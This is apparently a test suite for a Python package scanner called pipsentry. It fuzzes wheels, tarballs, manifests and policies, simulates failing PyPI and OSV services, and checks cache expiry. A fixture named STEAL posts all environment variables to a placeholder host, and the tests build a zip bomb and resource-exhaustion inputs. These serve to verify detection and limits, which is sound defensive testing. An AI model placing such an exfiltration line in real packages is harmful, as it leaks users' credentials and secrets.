"""Random input, exhausted limits, broken networks and old caches, end to end.

The rule in every case: a problem may add a named gap, but never turns into a PASS,
a traceback or lost evidence. Seeds are fixed, so a failure can be repeated.
"""

import ast
import io
import json
import random
import tarfile
import time
import zipfile
from dataclasses import asdict

import pytest
from conftest import make_wheel
from variants import VARIANTS

from pipsentry.cli import main
from pipsentry.extract import extract_source
from pipsentry.models import Finding
from pipsentry.scoring import SIGNALS, score_findings
from pipsentry.settings import PolicyError, parse_settings
from pipsentry.static_analysis.analyzer import analyze_tar, analyze_wheel
from pipsentry.static_analysis.flow import analyze_program
from pipsentry.static_analysis.worker import examine_archive

STEAL = (
    "import os, requests\nrequests.post('https://x.invalid', json=dict(os.environ))\n"
)
SOURCES = [
    text
    for _, _, _, files in VARIANTS
    for name, text in files.items()
    if name.endswith(".py")
]


def wheel_bytes(files):
    [content] = make_wheel("demo", "1.0", files).values()
    return content


# Properties


@pytest.mark.parametrize("seed", range(20))
def test_weak_findings_never_add_up_to_block(seed):
    rng = random.Random(seed)
    weak = [c for c, s in SIGNALS.items() if s.severity != "high"]
    found = [
        asdict(Finding(rng.choice(weak), "r")) for _ in range(rng.randrange(1, 300))
    ]
    risk = score_findings(found)
    assert risk["severity"] != "high"
    # Order does not matter, and more evidence never lowers the result.
    rng.shuffle(found)
    assert score_findings(found) == risk
    more = [*found, asdict(Finding("remote_execution", "r", severity="high"))]
    assert score_findings(more)["severity"] == "high"


@pytest.mark.parametrize("seed", range(20))
def test_harmless_code_around_an_attack_does_not_hide_it(seed):
    rng = random.Random(seed)
    filler = [
        "x{0} = [i * 2 for i in range(9)]\n",
        "def f{0}(a, b=1):\n    return a + b\n",
        "class C{0}:\n    y = 1\n    def m(self):\n        return self.y\n",
        "try:\n    import json\nexcept ImportError:\n    json = None\n",
        "if len('a') == {0}:\n    z = 1\nelse:\n    z = 2\n",
        "'''text {0}'''\n",
    ]
    before, after = (
        "".join(rng.choice(filler).format(i) for i in range(rng.randrange(40)))
        for _ in range(2)
    )
    found = analyze_program(
        {"demo/__init__.py": (before + STEAL + after).encode()}, wheel=True
    )
    assert "environment_transfer" in {f.check for f in found}


# Random input


def damaged(content: bytes, rng: random.Random) -> bytes:
    data = bytearray(content)
    for _ in range(rng.randrange(1, 12)):
        action, at = rng.randrange(4), rng.randrange(max(1, len(data)))
        if action == 0:
            data[at : at + 1] = bytes([rng.randrange(256)])
        elif action == 1:
            del data[at : at + rng.randrange(1, 60)]
        elif action == 2:
            data[at:at] = rng.randbytes(rng.randrange(1, 30))
        else:
            data[at:at] = data[at : at + rng.randrange(1, 80)]
    return bytes(data)


@pytest.mark.parametrize("seed", range(40))
def test_damaged_archives_never_crash_or_look_clean(tmp_path, seed):
    rng = random.Random(seed)
    files = {
        "demo/__init__.py": STEAL,
        "x.pth": "import demo\n",
        "demo/b.py": "X = 1\n" * 50,
    }
    path = tmp_path / "demo-1.0-py3-none-any.whl"
    path.write_bytes(damaged(wheel_bytes(files), rng))
    assert analyze_wheel(path)
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, text in files.items():
            member = tarfile.TarInfo(f"demo-1.0/{name}")
            member.size = len(text)
            archive.addfile(member, io.BytesIO(text.encode()))
    path = tmp_path / "demo-1.0.tar.gz"
    path.write_bytes(damaged(buffer.getvalue(), rng))
    assert analyze_tar(path)


def mutated(rng: random.Random) -> str:
    """Valid Python made by mixing statements and swapping parts of expressions."""
    body = [n for s in rng.sample(SOURCES, 3) for n in ast.parse(s).body]
    rng.shuffle(body)
    tree = ast.Module(body, [])
    expressions = [n for n in ast.walk(tree) if isinstance(n, ast.expr)]
    for node in ast.walk(tree):
        for name, value in ast.iter_fields(node):
            if isinstance(value, ast.expr) and rng.random() < 0.08:
                setattr(
                    node,
                    name,
                    ast.parse(ast.unparse(rng.choice(expressions)), mode="eval").body,
                )
    return ast.unparse(tree)


@pytest.mark.parametrize("seed", range(60))
def test_random_programs_do_not_break_the_interpreter(seed):
    try:
        source = mutated(random.Random(seed))
        ast.parse(source)
    except (SyntaxError, ValueError, RecursionError):
        pytest.skip("The mix is not valid Python.")
    start = time.monotonic()
    found = analyze_program(
        {"demo/__init__.py": source.encode()}, wheel=True, steps=200_000
    )
    assert not [f.reason for f in found if "internal error" in f.reason], source
    assert time.monotonic() - start < 20


@pytest.mark.parametrize(
    ("name", "text"),
    [
        (
            "requirements.txt",
            "demo[a]==1.0 ; python_version > '3' --hash=sha256:" + "a" * 64,
        ),
        ("pyproject.toml", "[project]\nname = 'x'\ndependencies = ['demo>=1']\n"),
        (
            "pylock.toml",
            "lock-version = '1.0'\n[[packages]]\nname = 'demo'\nversion = '1'\n",
        ),
        (
            "uv.lock",
            "version = 1\n[[package]]\nname = 'demo'\nversion = '1'\nsource = { registry = 'https://pypi.org/simple' }\n",
        ),
        ("poetry.lock", "[[package]]\nname = 'demo'\nversion = '1'\nfiles = []\n"),
        ("Pipfile.lock", '{"default": {"demo": {"version": "==1", "hashes": []}}}'),
        ("setup.cfg", "[options]\ninstall_requires =\n  demo>=1\n"),
    ],
)
def test_damaged_manifests_are_handled(tmp_path, name, text):
    for seed in range(60):
        path = tmp_path / name
        path.write_bytes(damaged(text.encode(), random.Random(seed)))
        try:
            extract_source(path)
        except (ValueError, OSError):
            pass  # The command shows these as an error.


def test_damaged_policies_are_refused_or_valid():
    text = b"[tool.pipsentry]\ncooldown-days = 7\nfail-on = 'review'\n"
    for seed in range(200):
        try:
            parse_settings(damaged(text, random.Random(seed)))
        except PolicyError:
            pass


# Limits


def test_a_zip_bomb_is_refused_quickly(tmp_path):
    path = tmp_path / "demo-1.0-py3-none-any.whl"
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as archive:
        for number in range(30):
            archive.writestr(f"demo/{number}.py", b"#" * 20 * 1024 * 1024)
    start = time.monotonic()
    code = main(["scan", str(path), "--fail-on", "review"])
    assert code == 1 and time.monotonic() - start < 60


@pytest.mark.parametrize(
    "source",
    [
        "x = " + "(" * 5000 + ")" * 5000,
        "x = " + "-" * 50_000 + "1",
        "a = 'x' * 10**9 * 10**9\n",
        "x = 9 ** 9 ** 9 ** 9\n",
        "def f(n):\n    return f(n + 1)\nf(0)\n",
        "for a in range(10**9):\n    for b in range(10**9):\n        c = a * b\n",
        "s = 'a'\n" + "s = s + s\n" * 60,
        "class A(A):\n    pass\nA()\n",
        "x = []\nx.append(x)\nprint(*x)\n''.join(x)\n",
        "d = {}\nd['a'] = d\nfor k in d.items():\n    d.update(d)\n",
    ],
)
def test_expensive_source_stays_bounded(tmp_path, source):
    path = tmp_path / "demo-1.0-py3-none-any.whl"
    path.write_bytes(wheel_bytes({"demo/a.py": source, "demo/__init__.py": STEAL}))
    start = time.monotonic()
    found = {f.check for f in examine_archive(path, path.name).findings}
    assert "environment_transfer" in found
    assert time.monotonic() - start < 30


# Network


class Broken:
    """Wraps the fake PyPI and breaks one kind of request."""

    def __init__(self, fake, part, how):
        self.fake, self.part, self.how, self.on = fake, part, how, True

    def _maybe(self, url, answer):
        if not self.on or self.part not in url:
            return answer
        if self.how == "drop":
            raise __import__("requests").exceptions.ConnectionError("no route")
        if self.how in (404, 429, 500, 503):
            answer.status_code, answer.body = self.how, b""
        elif self.how == "truncate":
            answer.body = answer.body[: len(answer.body) // 2]
        elif self.how == "garbage":
            answer.body = b"<html>captive portal</html>"
        return answer

    def get(self, url, **kwargs):
        return self._maybe(url, self.fake.get(url, **kwargs))

    def post(self, url, **kwargs):
        return self._maybe(url, self.fake.post(url, **kwargs))

    def close(self):
        pass


@pytest.fixture
def broken(pypi, monkeypatch):
    fake = pypi(
        {"demo": {"1.0": make_wheel("demo", "1.0", {"demo/__init__.py": "X = 1\n"})}}
    )
    monkeypatch.setattr("pipsentry.http._sleep", lambda _: None)

    def install(part, how):
        session = Broken(fake, part, how)
        monkeypatch.setattr("requests.Session", lambda: session)
        return session

    return install


@pytest.mark.parametrize("how", ["drop", 429, 500, 503, "truncate", "garbage"])
@pytest.mark.parametrize("part", ["/simple/", "/pypi/", "files.python", "api.osv.dev"])
def test_no_failing_service_can_lead_to_a_pass(broken, capsys, part, how):
    broken(part, how)
    code = main(["check", "demo", "--json"])
    captured = capsys.readouterr()
    assert code == 1 and "Traceback" not in captured.err
    report = json.loads(captured.out)
    assert report["verdict"] in ("INCOMPLETE", "BLOCK")
    shown = report["warnings"] + [
        f["reason"] for p in report["packages"].values() for f in p["findings"]
    ]
    assert shown


def test_a_changed_file_is_a_hash_mismatch(broken, capsys):
    broken("files.python", "truncate")
    main(["check", "demo", "--json", "--no-cache"])
    report = json.loads(capsys.readouterr().out)["packages"]["demo"]
    assert report["verdict"] != "PASS"


# Caches


def test_old_answers_are_not_reused(broken, capsys, monkeypatch):
    session = broken("", "drop")
    session.on = False
    assert main(["check", "demo"]) == 0
    session.on = True
    # Within the lifetime of each answer, the cache is enough.
    assert main(["check", "demo"]) == 0
    later = time.time() + 30 * 86400
    monkeypatch.setattr("pipsentry.pypi_client._now", lambda: later)
    capsys.readouterr()
    assert main(["check", "demo", "--json"]) == 1
    assert json.loads(capsys.readouterr().out)["verdict"] == "INCOMPLETE"


def test_a_new_advisory_is_seen_once_the_short_lifetime_ends(pypi, capsys, monkeypatch):
    fake = pypi(
        {"demo": {"1.0": make_wheel("demo", "1.0", {"demo/__init__.py": "X = 1\n"})}}
    )
    assert main(["check", "demo"]) == 0
    fake.osv.append(
        {
            "id": "MAL-2026-1",
            "modified": "2026-01-01T00:00:00Z",
            "affected": [
                {"package": {"name": "demo", "ecosystem": "PyPI"}, "versions": ["1.0"]}
            ],
        }
    )
    tomorrow = time.time() + 86400
    monkeypatch.setattr("pipsentry.pypi_client._now", lambda: tomorrow)
    capsys.readouterr()
    assert main(["check", "demo", "--json"]) == 1
    assert json.loads(capsys.readouterr().out)["verdict"] == "BLOCK"
